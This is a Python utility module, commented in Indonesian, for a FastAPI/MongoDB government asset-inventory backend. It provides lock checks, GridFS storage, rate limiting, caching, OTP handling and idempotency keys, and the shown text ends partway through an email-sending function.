"""
Shared utilities used across route modules.
Cache, audit logging, thumbnail generation, OTP, constants, limiter.
"""
import re
import os
import io
import sys
import uuid
import base64
import logging
import secrets
import string
import asyncio
import time
from contextvars import ContextVar
import jwt
from datetime import datetime, timezone
from pymongo import ReturnDocument
from pymongo.errors import DuplicateKeyError
from typing import Optional, List
from pathlib import Path

from cachetools import TTLCache
from fastapi import HTTPException
from PIL import Image as PILImage
# Pertahanan decompression-bomb (global proses, semua titik dekode PIL): batasi
# total piksel yang boleh didekode ke ~50MP (default Pillow ~89MP). Pillow
# melempar DecompressionBombError pada >2× nilai ini → cegah alokasi RAM
# raksasa dari berkas kecil-terkompres (mis. unggah foto TTD tamu e-sign).
PILImage.MAX_IMAGE_PIXELS = 50_000_000
from slowapi import Limiter
from slowapi.util import get_remote_address
import tinify
import resend

from asset_fields import SCALAR_FIELD_NAMES
from db import db, fs_bucket
from gridfs_id_utils import coerce_gridfs_id

logger = logging.getLogger(__name__)


# --- Pengesahan lock guard ---
# Backend adalah sumber kebenaran: SEMUA jalur mutasi aset (create/PUT/PATCH/
# DELETE/batch/bulk-delete/import) wajib memanggil ini. Satu lookup kegiatan
# ber-indeks (inventory_activities.id) — murah dan konsisten.
SEALED_DETAIL = "Kegiatan sudah disahkan dan terkunci"


async def ensure_activity_not_sealed(activity_id):
    """Raise HTTP 423 (Locked) bila kegiatan sudah disahkan (status_pengesahan)."""
    if not activity_id:
        return
    sealed = await db.inventory_activities.find_one(
        {"id": activity_id, "status_pengesahan": "disahkan"}, {"_id": 0, "id": 1}
    )
    if sealed:
        raise HTTPException(status_code=423, detail=SEALED_DETAIL)


# --- Kunci periode pelaporan (tutup buku) ---
# Pengesahan kegiatan inventarisasi menyegel HASIL SENSUS (kondisi, keberadaan,
# foto; dokumen bertanda tangan diarsipkan saat disahkan). Transaksi nilai
# yang terjadi SESUDAH sensus — kapitalisasi pemeliharaan, revaluasi — adalah
# peristiwa baru berdokumen sendiri yang wajib dibukukan pada periode
# terjadinya (basis akrual). Gerbang yang tepat untuknya adalah periode
# pelaporan yang sudah dikunci (LBKP final), bukan segel kegiatan.

async def ensure_periode_terbuka(tanggal, activity_id="", kode_satker=None) -> None:
    """423 bila `tanggal` transaksi jatuh pada periode pelaporan TERKUNCI
    milik satker aset (Semester I/II atau Tahunan). Tanggal tak terbaca →
    lolos (validasi tanggal milik modul pemanggil)."""
    tgl = str(tanggal or "").strip()[:10]
    try:
        tahun, bulan = int(tgl[:4]), int(tgl[5:7])
    except (TypeError, ValueError):
        return
    if not 1 <= bulan <= 12:
        return
    ks = str(kode_satker or "").strip()
    if kode_satker is None and activity_id:
        act = await db.inventory_activities.find_one(
            {"id": activity_id}, {"_id": 0, "kode_satker": 1})
        ks = str((act or {}).get("kode_satker") or "").strip()
    sem = 1 if bulan <= 6 else 2
    p = await db.periode_pelaporan.find_one(
        {"status": "terkunci", "kode_satker": ks,
         "tahun": {"$in": [tahun, str(tahun)]},
         "semester": {"$in": [sem, str(sem), None]}},
        {"_id": 0, "label": 1})
    if p:
        raise HTTPException(
            status_code=423,
            detail=(f"Periode pelaporan {p.get('label') or tgl[:7]} sudah dikunci — "
                    f"transaksi bertanggal {tgl} tidak dapat dibukukan. Buka "
                    f"kunci periode (Pelaporan) dengan alasan, atau gunakan "
                    f"tanggal di periode yang masih terbuka."))


# --- Kode keluar BMN yang dihentikan dari penggunaan ---
# Kodefikasi transaksi SIMAK (registry aset_transaksi_ref): 401 = Penghentian
# Aset Dari Penggunaan (aset keluar dari Aset Tetap ke kelompok "BMN Dihentikan",
# disajikan sebagai Aset Lain-lain). Aset yang SEDANG dihentikan keluar dari
# kelompok itu dengan kode 39x, bukan 30x — kalau tidak, nilainya dikurangkan
# dua kali dari Aset Tetap (401 lalu 302).
KODE_KELUAR_DIHENTIKAN = {"301": "391", "302": "392", "303": "393"}


async def kode_keluar_aset(asset_id, kode: str) -> str:
    """Kode jurnal keluar yang tepat untuk aset: 30x → 39x bila jurnal
    henti-guna terakhir aset adalah 401 (belum dipulihkan 402)."""
    kode = str(kode or "")
    if kode not in KODE_KELUAR_DIHENTIKAN or not asset_id:
        return kode
    terakhir = await db.mutasi_bmn.find(
        {"asset_id": asset_id, "kode_transaksi": {"$in": ["401", "402"]}},
        {"_id": 0, "kode_transaksi": 1}).sort(
        [("tanggal_buku", -1), ("created_at", -1)]).to_list(1)
    if terakhir and terakhir[0].get("kode_transaksi") == "401":
        return KODE_KELUAR_DIHENTIKAN[kode]
    return kode


def info_pinjaman_aktif(aset) -> dict:
    """{} bila aset TIDAK sedang dipinjam; selain itu {bast_id, nomor,
    peminjam, jangka_sampai}. Aset dianggap dipinjam bila amanah BAST
    terakhirnya adalah penyerahan (aksi "serah") lewat BAST penggunaan
    sementara — penanda ini dipasang finalisasi BAST (portal_bast) dan
    dilepas BAST pengembalian. MURNI."""
    a = aset or {}
    bt = a.get("bast_terakhir") or {}
    am = a.get("amanah_bast") or {}
    if (bt.get("jenis") != "penggunaan_sementara" or am.get("aksi") != "serah"
            or am.get("bast_id") != bt.get("id")):
        return {}
    return {"bast_id": bt.get("id"), "nomor": bt.get("nomor") or "",
            "peminjam": bt.get("penerima") or a.get("user") or ""}


PROJ_PINJAMAN = {"bast_terakhir": 1, "amanah_bast": 1, "user": 1,
                 "asset_code": 1, "NUP": 1}


async def pastikan_tidak_dipinjam(asset_ids, tindakan: str) -> None:
    """409 bila salah satu aset sedang dipinjam (BAST penggunaan sementara
    aktif). Barang yang masih di tangan peminjam harus dikembalikan dulu
    lewat BAST Pengembalian sebelum dihapus, dipindahtangankan, dihentikan,
    atau diserahkan ke pihak lain — kalau tidak, amanah peminjam tertinggal
    pada barang yang sudah keluar dari penguasaan satker."""
    ids = [str(x) for x in (asset_ids or []) if x]
    if not ids:
        return
    async for a in db.assets.find({"id": {"$in": ids}}, {"_id": 0, **PROJ_PINJAMAN}):
        p = info_pinjaman_aktif(a)
        if p:
            raise HTTPException(status_code=409, detail=(
                f"Aset {a.get('asset_code') or ''} NUP {a.get('NUP') or ''} sedang "
                f"dipinjam {p['peminjam'] or 'pegawai'} (BAST {p['nomor'] or p['bast_id']}). "
                f"Selesaikan BAST Pengembalian dahulu sebelum {tindakan}."))


async def pastikan_tidak_dimanfaatkan(asset_ids, tindakan: str) -> None:
    """409 bila salah satu aset masih terikat perjanjian PEMANFAATAN yang
    belum berakhir (sewa, pinjam pakai, KSP, BGS/BSG, KSPI, KETUPI). Aset
    yang masih dikuasai mitra berdasarkan perjanjian tidak dapat dihapus,
    dipindahtangankan, dimusnahkan, atau dialihstatuskan sebelum perjanjian
    berakhir/diakhiri — kalau tidak, register pemanfaatan menunjuk barang yang
    sudah keluar dari pembukuan."""
    from datetime import timedelta
    ids = [str(x) for x in (asset_ids or []) if x]
    if not ids:
        return
    hari_ini = (datetime.now(timezone.utc) + timedelta(hours=8)).date().isoformat()
    p = await db.pemanfaatan.find_one(
        {"asset_id": {"$in": ids}, "berakhir": {"$gte": hari_ini}},
        {"_id": 0, "asset_code": 1, "NUP": 1, "bentuk": 1, "mitra": 1,
         "berakhir": 1, "nomor_perjanjian": 1})
    if p:
        from pemanfaatan_utils import BENTUK_PEMANFAATAN
        bentuk = BENTUK_PEMANFAATAN.get(p.get("bentuk"), (p.get("bentuk") or "",))[0]
        raise HTTPException(status_code=409, detail=(
            f"Aset {p.get('asset_code') or ''} NUP {p.get('NUP') or ''} masih dalam "
            f"{bentuk} dengan {p.get('mitra') or 'mitra'} sampai {p.get('berakhir')}"
            + (f" (perjanjian {p['nomor_perjanjian']})" if p.get("nomor_perjanjian") else "")
            + f". Akhiri perjanjian dahulu sebelum {tindakan}."))


async def proyeksikan_penghentian(asset_id, aktif: bool, tanggal: str,
                                  sumber: str, ref_id: str = "") -> None:
    """Proyeksi master `penghentian` (Prinsip 3: jurnal 401/402 = transaksi,
    master = proyeksi). Dibaca laporan posisi (DBKP/LBKP/CaLBMN) untuk
    menyajikan aset yang dihentikan dari penggunaan sebagai Aset Lain-lain,
    bukan Aset Tetap. Best-effort: jurnal sudah tercatat; kegagalan di sini
    tak boleh menggagalkan transisi (backfill startup memperbaikinya)."""
    if not asset_id:
        return
    tgl = str(tanggal or "").strip()[:10] or datetime.now(timezone.utc).isoformat()[:10]
    if aktif:
        nilai = {"penghentian": {"aktif": True, "tanggal": tgl,
                                 "sumber": sumber, "ref_id": str(ref_id or "")}}
    else:
        nilai = {"penghentian.aktif": False, "penghentian.tanggal_kembali": tgl}
    try:
        await db.assets.update_one({"id": asset_id},
                                   {"$set": nilai, "$inc": {"version": 1}})
    except Exception as e:  # pragma: no cover — best-effort
        logger.warning(f"Proyeksi penghentian {asset_id} gagal: {e}")


async def backfill_penghentian_dari_jurnal() -> int:
    """Pasang proyeksi `penghentian` untuk aset yang jurnal 401/402
    terakhirnya 401 tetapi belum berpenanda (data sebelum proyeksi ada).
    Idempoten: aset yang sudah berpenanda tidak disentuh."""
    terakhir = {}
    async for j in db.mutasi_bmn.find(
            {"kode_transaksi": {"$in": ["401", "402"]}},
            {"_id": 0, "asset_id": 1, "kode_transaksi": 1, "tanggal_buku": 1,
             "created_at": 1, "ref_id": 1}).sort(
            [("tanggal_buku", 1), ("created_at", 1)]):
        terakhir[j.get("asset_id")] = j
    n = 0
    for aid, j in terakhir.items():
        if not aid or j.get("kode_transaksi") != "401":
            continue
        res = await db.assets.update_one(
            {"id": aid, "penghentian": {"$exists": False}},
            {"$set": {"penghentian": {
                "aktif": True, "tanggal": str(j.get("tanggal_buku") or "")[:10],
                "sumber": "backfill_jurnal", "ref_id": str(j.get("ref_id") or "")}},
             "$inc": {"version": 1}})
        n += res.modified_count
    return n


# --- Shared base64 / data-URL helpers ---
# Centralized here so all 6+ places that decode "data:image/...;base64,..."
# strings use identical logic (DRY). Previously each route had its own
# slightly-different implementation, leading to subtle bugs (e.g. one used
# `,` split, another `base64,`, another no header tolerance at all).

def decode_data_url(data_url: Optional[str]) -> bytes:
    """Decode a `data:<mime>;base64,...` string OR a raw base64 string into bytes.

    Returns b'' on any failure (never raises) so callers can use truthy checks
    without try/except boilerplate.
    """
    if not data_url or not isinstance(data_url, str):
        return b""
    try:
        if "base64," in data_url:
            _, encoded = data_url.split("base64,", 1)
        elif data_url.startswith("data:"):
            # data: prefix without 'base64,' marker — unsupported, treat as raw
            encoded = data_url
        else:
            encoded = data_url
        return base64.b64decode(encoded)
    except Exception as e:
        logger.debug(f"decode_data_url failed: {e}")
        return b""


# --- GridFS Photo Helpers ---
async def store_photo_to_gridfs(photo_base64: str) -> str:
    """Store a base64 photo in GridFS and return the GridFS ID as string.

    RAISES bila gagal (decode/tulis). Dulu fungsi ini mengembalikan "" secara
    diam-diam — pasca migrasi GridFS-only itu berarti byte foto HILANG PERMANEN
    sementara API melapor sukses (dan blob lama ikut terhapus). Semua pemanggil
    punya jalur rollback/penanganan error; kegagalan harus terdengar."""
    photo_bytes = decode_data_url(photo_base64)
    if not photo_bytes:
        raise ValueError("Foto tidak valid (bukan base64 gambar)")
    # GERBANG KOMPRESI. Inilah titik cekik enam jalur tulis foto sekaligus —
    # termasuk PATCH /assets/{id} yang dipakai halaman EDIT aset, jalur yang
    # dilaporkan pemilik menyimpan foto kamera TANPA terkompres. Dulu bita
    # ditulis apa adanya dan `content_type` dikeraskan "image/jpeg" walau
    # isinya PNG.
    #
    # `tulis_media` fail-open: kegagalan kompresi menyimpan bita asli, tidak
    # menggagalkan unggahan. Kontrak "RAISES bila gagal" di atas tetap hanya
    # berlaku untuk kegagalan decode/tulis, bukan kegagalan kompresi.
    from gerbang_media import tulis_media
    file_id, _meta = await tulis_media(
        photo_bytes, nama=f"photo_{uuid.uuid4()}.jpg",
        content_type="image/jpeg", kelas="auto")
    return file_id


async def get_photo_from_gridfs(gridfs_id: str) -> Optional[bytes]:
    """Retrieve a photo from GridFS by its ID string. Memakai `coerce_gridfs_id`
    (toleran) — selaras jalur unduh lain (regen cover thumbnail_index, migrasi,
    impor backup)."""
    try:
        grid_out = await fs_bucket.open_download_stream(coerce_gridfs_id(gridfs_id))
        return await grid_out.read()
    except Exception as e:
        logger.error(f"GridFS read error for {gridfs_id}: {e}")
        return None


async def delete_photo_from_gridfs(gridfs_id: str):
    """Delete a photo from GridFS."""
    try:
        from checklist_storage import retire_if_managed
        if await retire_if_managed(db, gridfs_id):
            return
        from bson import ObjectId
        await fs_bucket.delete(ObjectId(gridfs_id))
    except Exception as e:
        logger.error(f"GridFS delete error for {gridfs_id}: {e}")


def generate_photo_thumbnail(photo_base64: str, size: int = 100, quality: int = 70) -> Optional[str]:
    """Generate a small thumbnail from a base64 photo."""
    return create_thumbnail(photo_base64, size=size, quality=quality)


# --- GridFS Document Helpers (for PDFs) ---
async def store_document_to_gridfs(doc_base64: str, filename: str = "document.pdf") -> str:
    """Store a base64 document (PDF) in GridFS and return the GridFS ID as string.

    Used by `inventory_activities` to keep the parent doc tiny — large PDFs
    inline easily blow past the 16MB BSON limit when 3-5 are attached.
    """
    doc_bytes = decode_data_url(doc_base64)
    if not doc_bytes:
        return ""
    try:
        # GERBANG KOMPRESI untuk PDF. Penjaga PDF ber-TANDA TANGAN DIGITAL ada
        # di dalam gerbang dan berjalan SEBELUM penyedia mana pun — dokumen
        # ber-TTE tak pernah dikirim ke pihak ketiga.
        from gerbang_media import tulis_media
        file_id, _meta = await tulis_media(
            doc_bytes, nama=filename or f"document_{uuid.uuid4()}.pdf",
            content_type="application/pdf", kelas="auto")
        return file_id
    except Exception as e:
        logger.error(f"GridFS document store error: {e}")
        return ""


async def get_document_from_gridfs(gridfs_id: str) -> Optional[bytes]:
    """Retrieve a document from GridFS by its ID string."""
    try:
        from bson import ObjectId
        grid_out = await fs_bucket.open_download_stream(ObjectId(gridfs_id))
        return await grid_out.read()
    except Exception as e:
        logger.error(f"GridFS document read error for {gridfs_id}: {e}")
        return None


async def delete_document_from_gridfs(gridfs_id: str):
    """Hapus lampiran yang tidak lagi menjadi bukti BAST/arsip atau PDF TTD.

    Aset boleh melepas referensinya tanpa menghapus bukti milik dokumen sumber.
    Pagar ini sengaja lintas-satker: id blob menunjuk byte yang sama. False
    berarti dipertahankan/gagal; kegagalan pemeriksaan TIDAK menjadi izin hapus.
    """
    try:
        from checklist_storage import retire_if_managed
        if await retire_if_managed(db, gridfs_id):
            return False
    except Exception:
        return False
    try:
        from bson import ObjectId
        fid = ObjectId(gridfs_id)
    except Exception:
        return False

    async def masih_dirujuk():
        # Hanya perlu satu hit, proyeksi kecil dan indeks per path; tidak
        # membaca daftar aset/bukti lengkap atau blob. Bentuk ObjectId juga
        # dilindungi bagi referensi lama yang belum diserialisasi ke string.
        nilai = {"$in": [str(fid), fid]}
        bast = await db.bast_serah_terima.find_one(
            {"$or": [{"bukti.file_id": nilai}, {"bukti_riwayat.file_id": nilai},
                     {"dokumen_akhir.file_id": nilai}]},
            {"_id": 1}, max_time_ms=2000)
        if bast:
            return True
        return bool(await db.signature_requests.find_one(
            {"dok_file_id": nilai}, {"_id": 1}, max_time_ms=2000))

    try:
        if await asyncio.wait_for(masih_dirujuk(), timeout=3):
            return False
    except Exception:
        logger.warning("Penghapusan GridFS ditahan: referensi bukti tidak dapat diperiksa")
        return False
    try:
        await fs_bucket.delete(fid)
        return True
    except Exception as e:
        logger.error(f"GridFS document delete error for {gridfs_id}: {e}")
        return False


# --- Rate Limiter ---
# KUNCI per-USER (dari JWT), bukan per-IP. Alasan karakteristik AMAN: banyak
# satker memakai SATU IP publik (NAT kantor) — dengan kunci per-IP, satu pengguna
# aktif bisa menghabiskan kuota & menahan rekan sekantornya. Per-user membuat tiap
# pengguna punya jatah sendiri. Endpoint publik tanpa token (login/OTP/registrasi)
# jatuh ke per-IP. Decode JWT TANPA lookup DB (murah, ~mikrodetik); exp diabaikan
# karena hanya dipakai sebagai KUNCI, bukan otorisasi.
_RL_JWT_SECRET = os.environ.get("JWT_SECRET")


def _rate_limit_key(request) -> str:
    raw = None
    try:
        auth = request.headers.get("authorization", "") if request else ""
    except Exception:
        auth = ""
    if auth.startswith("Bearer "):
        raw = auth.split(" ", 1)[1]
    else:
        try:
            raw = request.query_params.get("token") or None  # media/laporan ?token=
        except Exception:
            raw = None
    if raw and _RL_JWT_SECRET:
        try:
            payload = jwt.decode(raw, _RL_JWT_SECRET, algorithms=["HS256"],
                                 options={"verify_exp": False})
            uid = payload.get("user_id")
            if uid:
                return f"u:{uid}"
        except Exception:
            pass
    return f"ip:{get_remote_address(request)}"


# STORAGE BERSAMA lintas-worker (VPS jalankan 2 uvicorn worker) via MongoDB pada
# DATABASE + KOLEKSI TERDEDIKASI ("aman_ratelimit"/rl_counters/rl_windows) —
# TERISOLASI penuh dari data aplikasi (mustahil bentrok dgn koleksi `counters`
# app; tak ikut backup). Tanpa storage bersama, tiap worker punya penghitung
# sendiri → batas efektif jadi ~2× dan tak konsisten.
#
# AMAN saat Mongo bermasalah (teruji): serverSelectionTimeoutMS pendek +
# swallow_errors + in_memory_fallback → saat Mongo tak terjangkau, SATU permintaan
# lambat (~2s deteksi) lalu SEMUA jatuh ke penghitung in-memory (≈3µs), aplikasi
# tetap jalan & tetap membatasi. Pulih otomatis saat Mongo kembali.
#
# Rate-limit HANYA dipasang pada endpoint SPESIFIK yang berat/sensitif
# (auth/OTP, laporan, ekspor, impor, SIMAN, TTD) via dekorator @limiter.limit —
# BUKAN global middleware. Ini disengaja: aplikasi OFFLINE-FIRST, jalur panas
# (baca/simpan aset lapangan, heartbeat, snapshot delta) TIDAK boleh bergantung
# ke Mongo per-permintaan. Jatah per-user per-kategori itulah "pembagian tiap
# user": auth/OTP 3–10/mnt, laporan 6/mnt, ekspor 3–10/mnt, impor/SIMAN 3–6/mnt,
# TTD 15–60/mnt, master pegawai 10–30/mnt.
#
# PRIORITAS STORAGE: Redis (tercepat, bersama) → MongoDB (bersama) → in-memory.
# Redis dipakai HANYA bila REDIS_URL di-set (opsional); bila tidak, perilaku
# persis seperti sebelumnya (MongoDB bersama, atau in-memory bila MONGO_URL
# kosong). Semua ber-fallback in-memory saat backend storage bermasalah.
# Di lingkungan uji (pytest, infra-free) → memory:// biasa (tak menyentuh infra).
_RL_UNDER_PYTEST = "pytest" in sys.modules
_RL_REDIS = os.environ.get("REDIS_URL", "") if not _RL_UNDER_PYTEST else ""
_RL_MONGO = os.environ.get("MONGO_URL", "") if not _RL_UNDER_PYTEST else ""


def _bangun_limiter():
    if _RL_REDIS:
        try:
            lim = Limiter(
                key_func=_rate_limit_key,
                storage_uri=_RL_REDIS,
                strategy="fixed-window",
                swallow_errors=True,
                in_memory_fallback_enabled=True,
            )
            logger.info("Rate limiter: Redis bersama + fallback in-memory")
            return lim
        except Exception as e:
            # Paket redis tak ada / URI aneh → jangan matikan; coba MongoDB.
            logger.warning(f"Rate limiter Redis gagal init ({e}); coba MongoDB")
    if _RL_MONGO:
        _rl_sep = "&" if "?" in _RL_MONGO else "?"
        _rl_uri = f"{_RL_MONGO}{_rl_sep}serverSelectionTimeoutMS=1500&connectTimeoutMS=1500"
        try:
            lim = Limiter(
                key_func=_rate_limit_key,
                storage_uri=_rl_uri,
                storage_options={
                    "database_name": "aman_ratelimit",
                    "counter_collection_name": "rl_counters",
                    "window_collection_name": "rl_windows",
                },
                strategy="fixed-window",
                swallow_errors=True,
                in_memory_fallback_enabled=True,
            )
            logger.info("Rate limiter: MongoDB bersama (db=aman_ratelimit) + fallback in-memory")
            return lim
        except Exception as e:
            # Konstruksi gagal (mis. skema URI aneh) → jangan matikan aplikasi;
            # pakai in-memory per-worker.
            logger.warning(f"Rate limiter MongoDB gagal init ({e}); pakai in-memory per-worker")
    return Limiter(key_func=_rate_limit_key)


limiter = _bangun_limiter()

# --- Cache ringkasan (fallback per-worker) ---
_cache_categories = TTLCache(maxsize=1, ttl=300)
_cache_filter_opts = TTLCache(maxsize=50, ttl=180)
_cache_stats = TTLCache(maxsize=100, ttl=60)
_cache_analytics = TTLCache(maxsize=50, ttl=120)

# --- Cache BERSAMA lintas-worker via Redis (opsional, ber-feature-flag) ---
# Bila REDIS_URL di-set, cache ringkasan dipindah ke Redis: satu sumber untuk
# ke-2 worker uvicorn + invalidasi seketika lintas worker (bump generasi) +
# beban Mongo turun. Bila REDIS_URL kosong → pakai TTLCache per-worker di atas
# persis seperti semula. Redis mati → operasi di-swallow (miss → hitung ulang).
from redis_utils import (redis_aktif as _redis_aktif, redis_get as _redis_get,
                         redis_set as _redis_set, bump_namespaces as _redis_bump)

# Registry namespace → (TTLCache lokal untuk fallback, TTL detik untuk Redis).
_cache_wasdal = TTLCache(maxsize=50, ttl=90)
# Halaman Pilih Kegiatan: jumlah/nilai aset per kegiatan dan "aset lintas
# kegiatan" — keduanya agregasi atas SELURUH aset satker, dulu dihitung ulang
# di setiap pembukaan halaman. Dibersihkan setiap tulis aset
# (`invalidate_asset_cache`), TTL hanya jaring pengaman.
_cache_kegiatan = TTLCache(maxsize=100, ttl=120)
_CACHE_LOCAL = {
    "filter_opts": _cache_filter_opts,
    "stats": _cache_stats,
    "analytics": _cache_analytics,
    "categories": _cache_categories,
    # Dasbor Wasdal memuat SELURUH aset + 6 register per kunjungan — TTL
    # pendek meredam muat ulang beruntun tanpa risiko data pemantauan basi.
    "wasdal": _cache_wasdal,
    "kegiatan": _cache_kegiatan,
}
_CACHE_TTL = {"filter_opts": 180, "stats": 60, "analytics": 120,
              "categories": 300, "wasdal": 90, "kegiatan": 120}


def kunci_cache_dari_kueri(_user, query: dict) -> str:
    """Kunci cache dari query FINAL (sesudah isolasi satker) + satker akun."""
    import hashlib
    sidik = repr(sorted((k, repr(v)) for k, v in (query or {}).items()))
    return f"{kode_satker_user(_user)}|{hashlib.sha1(sidik.encode()).hexdigest()}"


# Dataset generation partitions caches across restore/reset, including workers
# with Redis disabled. Cache epoch checks are bounded to one read per 3s/worker.
_CACHE_EPOCH_TTL = 3.0
_cache_epoch_state = (0.0, None, None)
_cache_query_epochs = ContextVar("cache_query_epochs", default=None)


async def _cache_epoch():
    global _cache_epoch_state
    now = time.monotonic()
    stamp, generation, database_identity = _cache_epoch_state
    if generation is not None and database_identity == id(db) and now - stamp < _CACHE_EPOCH_TTL:
        return generation
    row = await db.dataset_state.find_one({"_id": "batch_generation"}, {"generation": 1})
    current = str((row or {}).get("generation") or "legacy")
    if current != generation or database_identity != id(db):
        for cache in _CACHE_LOCAL.values():
            cache.clear()
    # Record read START time: a delayed old read may never extend a stale epoch.
    _cache_epoch_state = (now, current, id(db))
    return current


async def cache_get(namespace: str, key: str):
    """Capture query epoch; a late fill can never publish under a new dataset."""
    query_key = (namespace, key)
    captures = dict(_cache_query_epochs.get() or {})
    captures.pop(query_key, None)
    _cache_query_epochs.set(captures)
    try:
        epoch = await _cache_epoch()
    except Exception:
        # Storage outage: bypass cache rather than serving another dataset.
        return None
    captures[query_key] = epoch
    _cache_query_epochs.set(captures)
    scoped_key = f"{epoch}:{key}"
    if _redis_aktif():
        return await _redis_get(namespace, scoped_key)
    return _CACHE_LOCAL[namespace].get(scoped_key)


async def cache_set(namespace: str, key: str, value) -> None:
    captures = dict(_cache_query_epochs.get() or {})
    epoch = captures.pop((namespace, key), None)
    _cache_query_epochs.set(captures)
    if epoch is None:
        # No matching read/query snapshot in this async request context.
        return
    scoped_key = f"{epoch}:{key}"
    if _redis_aktif():
        await _redis_set(namespace, scoped_key, value, _CACHE_TTL[namespace])
    else:
        _CACHE_LOCAL[namespace][scoped_key] = value


def invalidate_category_cache():
    _cache_categories.clear()               # lokal (dipakai saat Redis nonaktif)
    _redis_bump(["categories"])             # bersama (no-op bila Redis nonaktif)

def invalidate_asset_cache():
    _cache_filter_opts.clear()
    _cache_stats.clear()
    _cache_analytics.clear()
    _cache_kegiatan.clear()
    _redis_bump(["filter_opts", "stats", "analytics", "kegiatan"])

# --- Tinify Config ---
TINIFY_API_KEY = os.environ.get("TINIFY_API_KEY", "")
TINIFY_AVAILABLE = False
if TINIFY_API_KEY:
    tinify.key = TINIFY_API_KEY
    TINIFY_AVAILABLE = True

# --- Resend Config ---
def _bersihkan_env(nilai) -> str:
    """Buang spasi/CR-LF & tanda kutip yang kerap ikut tersalin ke .env —
    kunci yang "terlihat benar" dengan \r di ujung (file diedit di Windows)
    atau terbungkus kutip ditolak Resend sebagai 401 invalid API key."""
    return str(nilai or "").strip().strip('"').strip("'").strip()


RESEND_API_KEY = _bersihkan_env(os.environ.get("RESEND_API_KEY", ""))
SENDER_EMAIL = _bersihkan_env(os.environ.get("SENDER_EMAIL", "")) or "onboarding@resend.dev"
if RESEND_API_KEY:
    resend.api_key = RESEND_API_KEY
    # Jejak diagnosa di log server (kunci di-masker): admin bisa memastikan
    # kunci yang TERBACA aplikasi sama dengan yang dimaksud.
    logger.info(
        f"Resend siap: kunci {RESEND_API_KEY[:5]}… (panjang {len(RESEND_API_KEY)}), "
        f"pengirim {SENDER_EMAIL}")

# --- OTP Store (MongoDB-backed for multi-replica support) ---

def generate_otp(length=6):
    # secrets (CSPRNG), bukan random — OTP dipakai utk verifikasi/reset akun.
    return ''.join(secrets.choice(string.digits) for _ in range(length))

async def store_otp(email, otp, user_data):
    """Store OTP in MongoDB with TTL expiry"""
    await db.otp_store.update_one(
        {"email": email},
        {"$set": {
            "email": email,
            "otp": otp,
            "user_data": user_data,
            "attempts": 0,  # OTP baru → reset penghitung gagal (anti brute-force)
            "expires_at": datetime.now(timezone.utc).timestamp() + 600,
            "created_at": datetime.now(timezone.utc)
        }},
        upsert=True
    )

async def get_otp(email):
    """Retrieve OTP from MongoDB"""
    doc = await db.otp_store.find_one({"email": email}, {"_id": 0})
    if not doc:
        return None
    if datetime.now(timezone.utc).timestamp() > doc.get("expires_at", 0):
        await db.otp_store.delete_one({"email": email})
        return None
    return doc

async def delete_otp(email):
    """Remove OTP from MongoDB"""
    await db.otp_store.delete_one({"email": email})


async def catat_gagal_otp(email, maks_percobaan=5) -> bool:
    """Catat 1 percobaan OTP GAGAL (atomik `$inc`). Bila mencapai batas, OTP
    DIHAPUS (invalidasi) supaya brute-force terkunci — penyerang harus meminta
    OTP baru, sehingga ruang tebak tetap kecil meski rate-limit hanya per-IP.
    Kembalikan True bila OTP baru saja dinonaktifkan (terkunci)."""
    doc = await db.otp_store.find_one_and_update(
        {"email": email},
        {"$inc": {"attempts": 1}},
        projection={"_id": 0, "attempts": 1},
        return_document=ReturnDocument.AFTER,
    )
    if doc and int(doc.get("attempts") or 0) >= maks_percobaan:
        await db.otp_store.delete_one({"email": email})
        return True
    return False

# --- Row Lock Store (Persistent via MongoDB, 5min TTL with heartbeat) ---
# Replaced in-memory TTLCache with MongoDB collection `row_locks`
# MongoDB TTL index auto-expires documents after `expires_at` passes

# --- Idempotency Key Store (MongoDB-backed, 24h TTL) ---
# Used to prevent duplicate writes when clients retry after network failures.
# TTL index on `created_at` (expireAfterSeconds=86400) is created in indexes.py.

def kunci_idem(key: str, user=None) -> str:
    """Ikat Idempotency-Key ke PEMILIKNYA (REVIEW-9 R15).

    Kunci datang dari header yang dipilih KLIEN. Bila disimpan apa adanya,
    siapa pun yang menebak/mengetahui kunci milik satker lain dapat MEMUTAR
    ULANG respons tersimpan mereka — isinya dokumen/register satker itu. Kunci
    efektif karenanya diberi awalan identitas pemanggil, sehingga kunci yang
    sama dari dua akun tak pernah bertabrakan.
    """
    k = str(key or "").strip()
    if not k:
        return ""
    uid = str((user or {}).get("id") or (user or {}).get("username") or "").strip()
    return f"{uid}:{k}" if uid else k


async def get_idempotent_response(key: str) -> Optional[dict]:
    """Return cached response for a given idempotency key, or None."""
    if not key:
        return None
    try:
        doc = await db.idempotency_keys.find_one({"key": key}, {"_id": 0, "response": 1, "status_code": 1})
        return doc
    except Exception:
        return None

async def store_idempotent_response(key: str, response: dict, status_code: int = 200):
    """Cache a successful response keyed by the client-provided idempotency key."""
    if not key:
        return
    try:
        await db.idempotency_keys.update_one(
            {"key": key},
            {"$set": {
                "key": key,
                "response": response,
                "status_code": status_code,
                "created_at": datetime.now(timezone.utc),
            }},
            upsert=True,
        )
    except Exception as e:
        logger.warning(f"Failed to cache idempotent response: {e}")


async def reserve_idempotency_key(key: str, stale_seconds: int = 30) -> str:
    """Atomically claim an idempotency key BEFORE doing the work, so two
    concurrent requests with the same key can't both execute.

    Returns "new" (proceed), "done" (a completed response is cached -> replay),
    or "pending" (another request is in flight -> the caller should 409).
    Fail-open: any infra error returns "new" so idempotency never blocks a
    legitimate request.
    """
    if not key:
        return "new"
    now = datetime.now(timezone.utc)
    try:
        await db.idempotency_keys.insert_one({"key": key, "created_at": now})
        return "new"
    except DuplicateKeyError:
        doc = await db.idempotency_keys.find_one({"key": key}, {"_id": 0, "response": 1, "created_at": 1})
        if doc and doc.get("response") is not None:
            return "done"
        ca = doc.get("created_at") if doc else None
        if ca is not None:
            if ca.tzinfo is None:
                ca = ca.replace(tzinfo=timezone.utc)
            if (now - ca).total_seconds() > stale_seconds:
                # Previous holder likely failed/abandoned -> take the slot over.
                await db.idempotency_keys.update_one({"key": key}, {"$set": {"created_at": now}})
                return "new"
        return "pending"
    except Exception as e:
        logger.warning(f"reserve_idempotency_key failed open: {e}")
        return "new"



async def send_otp_email(email: str, otp: str, name: str = "",
                         jenis: str = "otp_registrasi"):
    """Kirim OTP via Resend. Kembalikan (ok, alasan) — alasan berbahasa
    Indonesia yang ACTIONABLE bila gagal (kunci API kosong / domain pengirim
    belum terverifikasi / galat lain), bukan False bisu: pendaftar berulang
    kali "coba ulang" tanpa tahu emailnya memang mustahil terkirim.
    Galat sementara (jaringan/5xx) dicoba ulang otomatis SEKALI."""
    if not RESEND_API_KEY:
